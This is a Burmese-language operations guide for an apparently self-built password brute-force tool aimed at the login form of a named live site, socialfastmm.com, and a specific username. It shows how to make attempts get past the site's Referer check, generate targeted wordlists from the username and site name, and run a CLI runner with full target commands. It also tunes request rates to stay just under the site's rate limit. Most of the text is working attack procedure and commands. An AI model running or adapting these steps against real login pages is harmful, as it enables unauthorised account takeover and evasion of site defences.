# Brute force — "အတုလား၊ တကယ်လား" စစ်နည်း

Engine က အလုပ်လုပ်ရဲ့လား ဆိုတာ **wordlist မှန်တာနဲ့ မ စစ်နိုင်ဘူး**။
စစ်လို့ ရတဲ့ တစ်ခုတည်းသော နည်းက **အဖြေ သိပြီးသား နှစ်ခု** ကို တိုက်ကြည့်တာ။

---

## ၁။ Positive control — "မှန်တဲ့ စကားဝှက် ကို HIT ပြလား"

ကိုယ့်မှာ ရှိပြီးသား အကောင့်တစ်ခု (ဥပမာ ကိုယ့် admin) ရဲ့ password ကို
wordlist ထဲ **ထိပ်ဆုံးမှာ** ထည့်ပြီး run ပါ။

```
usernames : <မင်း အကောင့်>
passwords : <မင်း တကယ့် စကားဝှက်>
            wrong1
            wrong2
```

| ရလဒ် | အဓိပ္ပာယ် |
|---|---|
| `found = admin:realpass` | ✅ engine တကယ် အလုပ်လုပ်တယ် |
| `found = []` | 🔴 တစ်ခုခု မှားနေတယ် — အောက်က ဇယားကို ကြည့် |

## ၂။ Negative control — "မှားတဲ့ စကားဝှက် ကို HIT မ ပြဘူးလား"

wordlist မှာ **မှားတဲ့ စကားဝှက် သီးသန့်** ထားပြီး run ပါ။

| ရလဒ် | အဓိပ္ပာယ် |
|---|---|
| `found = []` | ✅ တိကျတယ် |
| `found = admin:wrong1` | 🔴 false positive — heuristic မ ကောင်းဘူး |

> ဒီ ၂ ခု ပေါင်းစပ်ရင်: **hit တစ်ခုက တကယ် ဟုတ်တယ်၊ hit မ ရှိတာက တကယ် မ ရှိတာလို့ ယုံလို့ ရပြီ**။

## ၃။ Counter တွေကို ဖတ်ပါ — ဒါက အရှင်းဆုံး သဲလွန်စ

Dashboard ရဲ့ stats မှာ `codes` နဲ့ `errors` ကို ကြည့်ပါ။

| `codes` | အဓိပ္ပာယ် | လုပ်ရမယ့် အလုပ် |
|---|---|---|
| `200` / `302` | request တကယ် ရောက်တယ် | ပုံမှန် |
| `401` | ရောက်တယ်၊ စကားဝှက် မှားတယ် | ပုံမှန် |
| **`400`** | **request ကို form ကို မ ရောက်ခင် ပယ်လိုက်တယ်** (CSRF/Referer) | 🔴 ဒါက "အတု" ရဲ့ အဓိက အကြောင်းရင်း |
| `403` / `429` / `503` | WAF / rate limit ပိတ်တယ် | `blocked` counter တက်မယ် — ခဏ ရပ်ပါ |
| `0` + `errors` | TCP/TLS မ ရောက်ဘူး | network/proxy စစ်ပါ |

`codes` မှာ `400` ချည်းပဲ ဆိုရင် **wordlist တစ်ခုလုံး ဘယ်လောက်ကြီးကြီး အသုံးမ ဝင်ဘူး** —
ဘယ် password မှ ဆာဗာ ဆီ မ ရောက်ဘူး။

---

## 2026-12-16 တွေ့ချက် — `400` ရဲ့ အကြောင်းရင်း

`socialfastmm.com` က login POST ကို **`Referer` header မ ပါရင်** ချက်ချင်း ပယ်တယ်:

```
POST /  (Referer မပါ)   → 400  40 bytes   "Unable to verify your domain submission."
POST /  (Referer ပါ)     → 401  72945 bytes  login page (စကားဝှက် မှား)
```

`_session()` က Referer မ ပို့ခဲ့လို့ attempt တိုင်း `400` ဖြစ်ပြီး **found ဘယ်တော့မှ မ ပေါ်ဘူး**။
ပြင်လိုက်တာ: `_session()` က target ရဲ့ origin ကို `Referer` + `Origin` အဖြစ် ထည့်တယ်။

စစ်ပြီးရလဒ် (မှားတဲ့ credential ၂ ခု၊ thread ၁၊ delay ၁s):

| build | attempts | codes | found |
|---|---|---|---|
| ဟောင်း (Referer မ ပါ) | 2 | `{'400': 2}` | `[]` |
| အသစ် (Referer ပါ) | 2 | `{'401': 2}` | `[]` |

`401` ဆိုတာ **ဆာဗာ က credential ကို တကယ် စစ်တယ်** ဆိုတဲ့ အထောက်အထား။

---

## Wordlist အစစ် run နည်း

Dashboard ရဲ့ `load_wordlist` က **၁၀၅ ခု** ပဲ (demo)။ အစစ်ဆိုတာ ဖိုင် ထဲက စာရင်း ဖြစ်တယ်။

### ဖိုင် ဘယ်မှာ ရှိလဲ

VPS ပေါ် ကို ဆွဲထားပြီးသား:

```bash
/opt/mhtlab/wordlists/top10k.txt      # SecLists 10k-most-common — 10,001 lines, 72 KB
```

အသစ် လိုရင်:
```bash
cd /opt/mhtlab/wordlists
curl -sSLO https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/10k-most-common.txt
mv 10k-most-common.txt top10k.txt
```

### ကိုယ်ပိုင် wordlist ဖန်တီးခြင်း — `tools/gen-wordlist.py`

Generic top-10k က အကောင့်နာမည်၊ ဆိုက်နာမည် ပါတဲ့ စကားဝှက်တွေ မ ပါဘူး။
ဒီ generator က seed word တွေကနေ case/leet/number/year/symbol variant တွေ ဆောက်တယ်:

```bash
python3 /opt/mhtlab/tools/gen-wordlist.py \
  --seed moehtetthar5 --seed socialfastmm --seed blackpink \
  --phrases --out /opt/mhtlab/wordlists/targeted.txt
# 5336 passwords
```

| flag | အဓိပ္ပာယ် |
|---|---|
| `--seed` | အကောင့်နာမည် / ဆိုက်နာမည် / brand (ထပ်ခါ ထည့်လို့ရ) |
| `--phrases` | `are`+`you`+`admin` လို ၂–၃ လုံး ပေါင်းစပ် |
| `--limit N` | ပထမ N ကြောင်းပဲ |

seed တစ်ခုကနေ `word`, `word+123`, `word+2026`, `word!`, `word@123`, `w0rd`
မျိုးတွေ ထွက်တယ် — ၅,၀၀၀ ကြောင်းလောက်ဆို ၁ vCPU ပေါ် **~၃၀ မိနစ်**။

### နည်း ၁ — dashboard ကနေ (နည်းတဲ့ စာရင်း)

`PASSWORDS` box ထဲ ကူးထည့် → `THREADS 2-3` → `DELAY 0.3` → `SUCCESS MARKER Logout` → EXECUTE။
၂,၀၀၀ ကြောင်းထက် ပိုရင် browser က လေးလာမယ် — နည်း ၂ ကို သုံးပါ။

### နည်း ၂ — CLI runner (ဖိုင်ကြီးအတွက်)

`/opt/mhtlab/tools/brute-run.py` — wordlist ဖိုင်ကို တိုက်ရိုက် ဖတ်ပြီး API ကို ခေါ်တယ်။
၂ စက္ကန့် တစ်ခါ progress ပြတယ်၊ `blocked` ၅ ခု ပြည့်ရင် **အလိုအလျောက် ရပ်တယ်**၊
တွေ့တာ `found-<timestamp>.txt` ထဲ ရေးတယ်။

```bash
# အရင် ၁,၀၀၀ ကြောင်းနဲ့ စမ်း
/opt/mhtlab/venv/bin/python /opt/mhtlab/tools/brute-run.py \
  --url https://socialfastmm.com/ \
  --user moehtetthar5 \
  --wordlist /opt/mhtlab/wordlists/top10k.txt \
  --limit 1000 --threads 2 --delay 0.3 --marker Logout
```

| flag | အဓိပ္ပာယ် |
|---|---|
| `--user` | username — ထပ်ခါ ရေးလို့ရ၊ `@file` နဲ့ ဖိုင်ကနေ ယူလို့ရ |
| `--limit N` | ပထမ N ကြောင်းပဲ (အရင် စမ်းဖို့) |
| `--threads` `--delay` | တစ်ချိန်တည်း / တစ်ခုစီ စောင့်ချိန် |
| `--marker` | `Logout` — empty ထားရင် heuristic |
| `--max-blocked` | ဘယ်နှခု ပိတ်ခံရရင် ရပ်မလဲ (default 5, `0` = မ ရပ်) |
| `--out` | ရလဒ် သိမ်းမယ့် ဖိုင် |

### အမြန်နှုန်း တွက်နည်း

`rate ≈ threads ÷ delay` — delay 0 ဆို thread တစ်ခုက response time ကို စောင့်တယ် (ဒီ site က ~0.8–1.7 s)။

| threads | delay | ရမယ့် rate | 10,000 ကြောင်း |
|---|---|---|---|
| 2 | 0.3 | ~3 rps | ~55 မိနစ် |
| 3 | 0.3 | ~5 rps | ~33 မိနစ် |
| 3 | 0 | ~4 rps (latency-bound) | ~40 မိနစ် |

> site ရဲ့ `limit_req` က ~10 rps မှာ စ ထိတယ် (အရင် တိုင်းထားတာ)။ **5 rps အောက်** ထားပါ။

> `nohup` နဲ့ run ရင် **`-u`** ထည့်ပါ — မ ထည့်ရင် stdout က 8 KB buffer ထဲ ပိတ်နေပြီး
> log ဖိုင် ဗလာနေမယ် (runner ထဲမှာ `flush=True` ထားပြီးသားမို့ နောက်ပိုင်း မ လိုအပ်တော့ဘူး)။

### ရလဒ် ဖတ်နည်း

```
     2s  attempts=4      codes={"401": 4}          blocked=0  found=0
```

- `codes` မှာ `401` ချည်း → ပုံမှန်၊ စကားဝှက် မ မှန်ဘူး
- `blocked` တက်လာ → site က ပိတ်နေတယ်၊ ရပ်ပါ (runner က ကိုယ်တိုင် ရပ်ပေးတယ်)
- `HIT  user : pass` ထွက် → `found-*.txt` ထဲ ရေး

တွေ့ပြီးရင် **ချက်ချင်း စကားဝှက် ပြောင်းပါ** — found ဖိုင်ကို လုံခြုံတဲ့ နေရာ ရွှေ့ပါ။

---

## စမ်းတဲ့အခါ သတိ

- **Login URL** ကို form ရဲ့ `action` အတိအကျ ထည့်ပါ။ `socialfastmm.com` ဆိုရင် action က `/` မို့
  `https://socialfastmm.com/` ပဲ။ `/site/login` စတာမျိုး မ ဟုတ်ဘူး။
- **Field name** ကို ဗလာ ထားပါ — engine က `LoginForm[username]` / `LoginForm[password]` ကို
  auto ရှာတယ် (event မှာ `fields auto: …` လို့ ပြမယ်)။
- **Threads ၁–၅** ပဲ။ 1 vCPU မို့ ၂၀ ဆို tool ကိုယ်တိုင် နှေးမယ်၊ site က rate limit လည်း ထိမယ်။
- **Auto CSRF** ဖွင့်ထားပါ (`_csrf` hidden input ကို session တစ်ခုစီ ယူတယ်)။
- `blocked` counter တက်လာရင် ရပ်ပါ — site ရဲ့ `limit_req` က မင်း IP ကို ပိတ်လိုက်တာ။
